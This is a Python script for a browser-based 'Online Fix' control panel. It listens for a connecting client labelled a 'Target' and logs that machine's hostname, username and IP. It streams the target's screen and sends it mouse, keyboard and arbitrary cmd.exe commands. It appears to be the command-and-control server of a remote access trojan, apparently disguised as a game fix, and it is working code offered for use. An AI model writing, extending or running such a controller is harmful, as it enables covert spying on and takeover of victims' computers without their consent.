#!/usr/bin/env python3
"""
Online Fix - Web Control Panel
Run this on Linux, then open http://localhost:8080 in your browser
"""
import socket
import threading
import json
import struct
import base64
import http.server
import socketserver
import webbrowser
import urllib.parse
import time
from http import HTTPStatus
from io import BytesIO
from PIL import Image

class monitorController:
    def __init__(self, port=5555):
        self.port = port
        self.server = None
        self.client_socket = None
        self.client_addr = None
        self.running = False
        self.screen_width = 0
        self.screen_height = 0
        self.current_image_png = None
        self.last_screenshot_time = 0
        self.screenshot_requested = False
        
    def start_server(self):
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.settimeout(1)
        
        # Try multiple ports if the first one is in use
        for p in range(self.port, self.port + 100):
            try:
                self.server.bind(('0.0.0.0', p))
                self.port = p
                break
            except OSError:
                continue
        else:
            print(f"[-] Could not bind to any port in range {self.port}-{self.port+99}")
            return
        
        self.server.listen(5)
        self.running = True
        print(f"[+] Sync Server listening on port {self.port}")
        threading.Thread(target=self.accept_client, daemon=True).start()
        
    def accept_client(self):
        while self.running:
            try:
                self.server.settimeout(1)
                self.client_socket, self.client_addr = self.server.accept()
                self.client_socket.settimeout(None)  # Blocking - keep connection alive
                print(f"[+] Client connected from {self.client_addr[0]}", flush=True)
                threading.Thread(target=self.handle_client, daemon=True).start()
                break
            except socket.timeout:
                continue
            except Exception as e:
                print(f"Accept error: {e}", flush=True)
                continue
    
    def handle_client(self):
        sock = self.client_socket
        while self.running:
            try:
                data_len = sock.recv(4)
                if not data_len:
                    break
                data_len = struct.unpack("!I", data_len)[0]
                data = b''
                while len(data) < data_len:
                    chunk = sock.recv(data_len - len(data))
                    if not chunk:
                        break
                    data += chunk
                message = json.loads(data.decode())
                self.handle_message(message)
            except Exception as e:
                print(f"[-] Client error: {e}", flush=True)
                break
        print("[-] Client disconnected", flush=True)
        if self.client_socket == sock:
            self.client_socket = None
            self.client_addr = None
    
    def handle_message(self, message):
        msg_type = message.get("type")
        
        if msg_type == "info":
            info = message.get("data", {})
            print(f"[+] Target: {info.get('hostname', 'Unknown')} - {info.get('username', 'Unknown')}")
            print(f"[+] IP: {info.get('ip', 'Unknown')}")
            
        elif msg_type == "screenshot":
            width = message.get("width", 0)
            height = message.get("height", 0)
            data = message.get("data", "")
            
            if width > 0 and height > 0 and data:
                try:
                    img_data = base64.b64decode(data)
                    self.screen_width = width
                    self.screen_height = height
                    
                    # Convert RGB to PNG
                    img = Image.frombytes('RGB', (width, height), img_data)
                    buf = BytesIO()
                    img.save(buf, format='PNG')
                    self.current_image_png = buf.getvalue()
                    self.last_screenshot_time = time.time()
                    self.screenshot_requested = False
                    
                    print(f"[+] Received screenshot: {width}x{height}")
                except Exception as e:
                    print(f"Screenshot decode error: {e}")
        
        elif msg_type == "command_result":
            result = message.get("result", "")
            print(f"[+] Command output:\n{result}")
    
    def send_message(self, message):
        try:
            if not self.client_socket:
                print("[-] No client socket")
                return
            data = json.dumps(message)
            self.client_socket.sendall(struct.pack("!I", len(data)) + data.encode())
            print(f"[->] Sent: {message.get('type', 'unknown')}")
        except Exception as e:
            print(f"[-] Send error: {e}")
    
    def request_screenshot(self):
        if self.client_socket and not self.screenshot_requested:
            self.send_message({"type": "screenshot"})
            self.screenshot_requested = True
    
    def stop(self):
        self.running = False
        if self.server:
            self.server.close()
        if self.client_socket:
            try:
                self.client_socket.close()
            except:
                pass


class WebHandler(http.server.BaseHTTPRequestHandler):
    controller = None
    
    def log_message(self, format, *args):
        pass
    
    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        
        if parsed.path == '/':
            self.send_response(HTTPStatus.OK)
            self.send_header('Content-Type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
        
        elif parsed.path == '/screen':
            if self.controller.current_image_png:
                self.send_response(HTTPStatus.OK)
                self.send_header('Content-Type', 'image/png')
                self.send_header('Cache-Control', 'no-cache, no-store')
                self.end_headers()
                self.wfile.write(self.controller.current_image_png)
            else:
                # Send a placeholder image
                self.send_response(HTTPStatus.NOT_FOUND)
                self.end_headers()
        
        elif parsed.path == '/info':
            self.send_response(HTTPStatus.OK)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            info = {
                "connected": self.controller.client_socket is not None,
                "client": self.controller.client_addr[0] if self.controller.client_addr else None,
                "width": self.controller.screen_width,
                "height": self.controller.screen_height,
                "last_screenshot": self.controller.last_screenshot_time
            }
            self.wfile.write(json.dumps(info).encode())
        
        elif parsed.path == '/screenshot':
            self.controller.request_screenshot()
            self.send_response(HTTPStatus.OK)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(b'{"status":"ok"}')
        
        elif parsed.path == '/start':
            self.send_response(HTTPStatus.OK)
            self.end_headers()
            self.wfile.write(b'{"status":"started"}')
        
        elif parsed.path == '/stop':
            self.controller.stop()
            self.send_response(HTTPStatus.OK)
            self.end_headers()
            self.wfile.write(b'{"status":"stopped"}')
        
        elif parsed.path == '/command':
            query = urllib.parse.parse_qs(parsed.query)
            cmd = query.get('cmd', [''])[0]
            if cmd and self.controller.client_socket:
                self.controller.send_message({"type": "command", "command": cmd})
            self.send_response(HTTPStatus.OK)
            self.end_headers()
        
        elif parsed.path == '/mouse':
            query = urllib.parse.parse_qs(parsed.query)
            action = query.get('action', [''])[0]
            x = int(query.get('x', [0])[0])
            y = int(query.get('y', [0])[0])
            button = query.get('button', ['left'])[0]
            
            if self.controller.client_socket:
                if action == 'move':
                    self.controller.send_message({"type": "mouse_move", "x": x, "y": y})
                elif action in ['down', 'up']:
                    self.controller.send_message({"type": "mouse_click", "button": button, "action": action})
            
            self.send_response(HTTPStatus.OK)
            self.end_headers()
        
        elif parsed.path == '/key':
            query = urllib.parse.parse_qs(parsed.query)
            key = query.get('key', [''])[0]
            action = query.get('action', ['down'])[0]
            
            if self.controller.client_socket and key:
                self.controller.send_message({"type": "key_press", "key": key, "action": action})
            
            self.send_response(HTTPStatus.OK)
            self.end_headers()
    
    def do_POST(self):
        self.do_GET()


HTML_CONTENT = '''
<!DOCTYPE html>
<html>
<head>
    <title>Online Fix - Control Panel</title>
    <meta charset="UTF-8">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', sans-serif;
            background: #1a1a2e;
            color: #eee;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        .header {
            background: #16213e;
            padding: 15px 20px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            border-bottom: 2px solid #0f3460;
        }
        .header h1 { font-size: 20px; color: #e94560; }
        .status { padding: 8px 15px; border-radius: 5px; font-weight: bold; }
        .status.connected { background: #00b894; }
        .status.disconnected { background: #e74c3c; }
        .controls {
            display: flex;
            gap: 10px;
            align-items: center;
        }
        button {
            padding: 8px 20px;
            border: none;
            border-radius: 5px;
            cursor: pointer;
            font-weight: bold;
            transition: all 0.2s;
        }
        .btn-start { background: #00b894; color: white; }
        .btn-start:hover { background: #00a383; }
        .btn-stop { background: #e74c3c; color: white; }
        .btn-stop:hover { background: #c0392b; }
        .btn-capture { background: #0984e3; color: white; }
        .btn-capture:hover { background: #0769b5; }
        .main {
            flex: 1;
            display: flex;
            padding: 20px;
            gap: 20px;
        }
        .screen-container {
            flex: 1;
            background: #0f0f23;
            border-radius: 10px;
            padding: 10px;
            position: relative;
            min-height: 500px;
            overflow: hidden;
        }
        #screen {
            width: 100%;
            height: 100%;
            object-fit: contain;
            border-radius: 5px;
            cursor: crosshair;
            background: #000;
        }
        .sidebar {
            width: 300px;
            background: #16213e;
            border-radius: 10px;
            padding: 15px;
        }
        .sidebar h3 {
            color: #e94560;
            margin-bottom: 10px;
            font-size: 14px;
        }
        .cmd-box {
            display: flex;
            gap: 5px;
            margin-bottom: 15px;
        }
        .cmd-box input {
            flex: 1;
            padding: 10px;
            border: none;
            border-radius: 5px;
            background: #0f0f23;
            color: #eee;
        }
        .cmd-box button {
            padding: 10px 15px;
            background: #e94560;
            color: white;
        }
        .info-box {
            background: #0f0f23;
            padding: 10px;
            border-radius: 5px;
            font-size: 12px;
            word-break: break-all;
        }
        .info-item {
            margin: 5px 0;
            padding: 5px;
            border-bottom: 1px solid #1a1a2e;
        }
        .info-label { color: #888; }
        .overlay {
            position: absolute;
            top: 10px;
            left: 10px;
            background: rgba(0,0,0,0.7);
            padding: 5px 10px;
            border-radius: 5px;
            font-size: 12px;
            z-index: 10;
        }
        .loading {
            position: absolute;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            font-size: 18px;
            color: #888;
        }
    </style>
</head>
<body>
    <div class="header">
        <h1>🖥️ Online Fix - Control Panel</h1>
        <div class="controls">
            <span id="status" class="status disconnected">Disconnected</span>
            <button class="btn-start" id="startBtn" onclick="startServer()">Start Server</button>
            <button class="btn-stop" id="stopBtn" onclick="stopServer()" disabled>Stop</button>
            <button class="btn-capture" id="captureBtn" onclick="captureScreen()" disabled>📸 Capture</button>
        </div>
    </div>
    
    <div class="main">
        <div class="screen-container">
            <div class="overlay" id="coords">Mouse: 0, 0</div>
            <div class="loading" id="loading">Waiting for connection...</div>
            <img id="screen" src="" alt="Remote Screen" onmousemove="onMouseMove(event)" 
                 onmousedown="onMouseDown(event)" onmouseup="onMouseUp(event)" oncontextmenu="return false;"
                 onload="onImageLoad()">
        </div>
        
        <div class="sidebar">
            <h3>📊 Status</h3>
            <div class="info-box">
                <div class="info-item"><span class="info-label">Client:</span> <span id="client">-</span></div>
                <div class="info-item"><span class="info-label">Resolution:</span> <span id="resolution">-</span></div>
                <div class="info-item"><span class="info-label">FPS:</span> <span id="fps">0</span></div>
                <div class="info-item"><span class="info-label">Last Update:</span> <span id="lastUpdate">-</span></div>
            </div>
            
            <h3 style="margin-top: 15px;">⌨️ Keyboard</h3>
            <div class="info-box">
                <div class="info-item">Type anywhere to control remote keyboard</div>
                <div class="info-item"><span class="info-label">Special keys:</span> Ctrl, Alt, Shift, Enter, Esc, Arrows</div>
            </div>
            
            <h3 style="margin-top: 15px;">🔧 Command</h3>
            <div class="cmd-box">
                <input type="text" id="cmdInput" placeholder="cmd.exe command..." onkeypress="if(event.key==='Enter')sendCommand()">
                <button onclick="sendCommand()">Run</button>
            </div>
        </div>
    </div>

    <script>
        let screenX = 0, screenY = 0;
        let frameCount = 0;
        let lastFpsTime = Date.now();
        let connected = false;
        let serverStarted = false;
        let screenshotInterval = null;
        
        function startServer() {
            serverStarted = true;
            document.getElementById('startBtn').disabled = true;
            document.getElementById('stopBtn').disabled = false;
            document.getElementById('captureBtn').disabled = false;
            document.getElementById('loading').textContent = 'Server running. Waiting for client...';
            pollInfo();
            
            // Start requesting screenshots every 100ms (even before connection)
            screenshotInterval = setInterval(() => {
                if (connected) {
                    fetch('/screenshot');
                }
            }, 100);
        }
        
        function stopServer() {
            serverStarted = false;
            connected = false;
            if (screenshotInterval) {
                clearInterval(screenshotInterval);
                screenshotInterval = null;
            }
            document.getElementById('startBtn').disabled = false;
            document.getElementById('stopBtn').disabled = true;
            document.getElementById('captureBtn').disabled = true;
            document.getElementById('status').className = 'status disconnected';
            document.getElementById('status').textContent = 'Disconnected';
            document.getElementById('loading').textContent = 'Waiting for connection...';
            document.getElementById('loading').style.display = 'block';
        }
        
        function pollInfo() {
            if (!serverStarted) return;
            
            fetch('/info').then(r => r.json()).then(data => {
                const wasConnected = connected;
                connected = data.connected;
                
                if (wasConnected !== connected) {
                    console.log('Connection changed:', connected);
                }
                
                document.getElementById('status').className = 'status ' + (data.connected ? 'connected' : 'disconnected');
                document.getElementById('status').textContent = data.connected ? 'Connected' : 'Waiting for client...';
                document.getElementById('client').textContent = data.client || '-';
                document.getElementById('resolution').textContent = data.width && data.height ? data.width + 'x' + data.height : '-';
                
                if (data.connected) {
                    document.getElementById('loading').style.display = 'none';
                    document.getElementById('captureBtn').disabled = false;
                    // Request first screenshot immediately
                    fetch('/screenshot');
                } else {
                    document.getElementById('loading').style.display = 'block';
                    document.getElementById('captureBtn').disabled = true;
                }
                
                setTimeout(pollInfo, 500);
            }).catch(err => {
                console.error('Info fetch error:', err);
                setTimeout(pollInfo, 1000);
            });
        }
        
        function captureScreen() {
            if (!serverStarted) return;
            
            fetch('/screenshot').then(() => {
                const img = document.getElementById('screen');
                img.src = '/screen?t=' + Date.now();
            }).catch(err => console.error('Screenshot error:', err));
        }
        
        function onImageLoad() {
            frameCount++;
            const now = Date.now();
            if (now - lastFpsTime >= 1000) {
                document.getElementById('fps').textContent = frameCount;
                document.getElementById('lastUpdate').textContent = new Date().toLocaleTimeString();
                frameCount = 0;
                lastFpsTime = now;
            }
        }
        
        function onMouseMove(e) {
            const img = document.getElementById('screen');
            const rect = img.getBoundingClientRect();
            const x = e.clientX - rect.left;
            const y = e.clientY - rect.top;
            
            const resText = document.getElementById('resolution').textContent;
            if (resText !== '-' && resText.includes('x')) {
                const [w, h] = resText.split('x').map(Number);
                const scaleX = w / rect.width;
                const scaleY = h / rect.height;
                screenX = Math.round(x * scaleX);
                screenY = Math.round(y * scaleY);
            }
            
            document.getElementById('coords').textContent = 'Mouse: ' + screenX + ', ' + screenY;
            
            if (connected) {
                fetch('/mouse?action=move&x=' + screenX + '&y=' + screenY);
            }
        }
        
        function onMouseDown(e) {
            e.preventDefault();
            if (!connected) return;
            const btn = e.button === 2 ? 'right' : 'left';
            fetch('/mouse?action=down&button=' + btn);
            setTimeout(() => fetch('/mouse?action=up&button=' + btn), 50);
        }
        
        function onMouseUp(e) {
            if (!connected) return;
            const btn = e.button === 2 ? 'right' : 'left';
            fetch('/mouse?action=up&button=' + btn);
        }
        
        document.addEventListener('keydown', (e) => {
            if (e.target.tagName === 'INPUT') return;
            if (!connected) return;
            
            let key = e.key;
            if (key === ' ') key = 'space';
            
            fetch('/key?key=' + encodeURIComponent(key) + '&action=down');
            setTimeout(() => fetch('/key?key=' + encodeURIComponent(key) + '&action=up'), 100);
        });
        
        function sendCommand() {
            const cmd = document.getElementById('cmdInput').value;
            if (cmd && connected) {
                fetch('/command?cmd=' + encodeURIComponent(cmd));
                document.getElementById('cmdInput').value = '';
            }
        }
    </script>
</body>
</html>
'''

def main():
    controller = monitorController(port=5555)
    WebHandler.controller = controller
    
    controller.start_server()
    
    web_port = 8081
    
    class ReuseAddrServer(socketserver.ThreadingTCPServer):
        allow_reuse_address = True
    
    # Try multiple ports if the first one is in use
    for p in range(web_port, web_port + 100):
        try:
            with ReuseAddrServer(("", p), WebHandler) as web_server:
                web_port = p
                print(f"[+] Web control panel: http://localhost:{web_port}")
                print(f"[+] Open http://localhost:{web_port} in your browser")
                try:
                    webbrowser.open(f"http://localhost:{web_port}")
                except:
                    pass
                print("[+] Press Ctrl+C to stop")
                
                try:
                    while controller.running:
                        web_server.handle_request()
                except KeyboardInterrupt:
                    controller.stop()
                break
        except OSError:
            continue
    else:
        print(f"[-] Could not bind web server to any port in range {web_port}-{web_port+99}")
        print("[+] Press Ctrl+C to stop")
        
        try:
            while controller.running:
                web_server.handle_request()
        except KeyboardInterrupt:
            controller.stop()

if __name__ == "__main__":
    main()
